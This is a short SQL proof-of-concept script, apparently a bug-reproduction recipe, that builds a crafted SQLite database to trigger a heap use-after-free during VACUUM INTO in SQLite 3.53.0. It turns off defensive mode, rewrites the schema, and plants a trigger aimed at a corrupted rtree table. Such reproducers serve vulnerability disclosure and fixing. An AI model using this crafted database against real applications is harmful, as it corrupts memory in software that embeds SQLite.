-- OSS-Scanner bug 28 / duper-cves o1prep recipe (SQLite 3.53.0 / Apple fork April 2026).
-- Build a crafted DB (do NOT VACUUM it here).  Shell needs ".dbconfig defensive off".
-- Reproduce (ASan build):
--   sqlite3_353_asan o1.db < pocs/01_rtree_trigger_uaf_build.sql
--   sqlite3_353_asan "file:o1.db?mode=ro" "VACUUM main INTO 'o1out.db';"
-- Expected on 3.53.0: AddressSanitizer heap-use-after-free READ of size 8 in
--   sqlite3BtreeEnter (Btree freed at sqlite3RunVacuum: sqlite3BtreeClose).
-- Non-ASan 3.53.0: VACUUM INTO returns rc=1 "no such table: main.r_rowid" (no crash on Linux).
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END');
PRAGMA writable_schema=RESET;
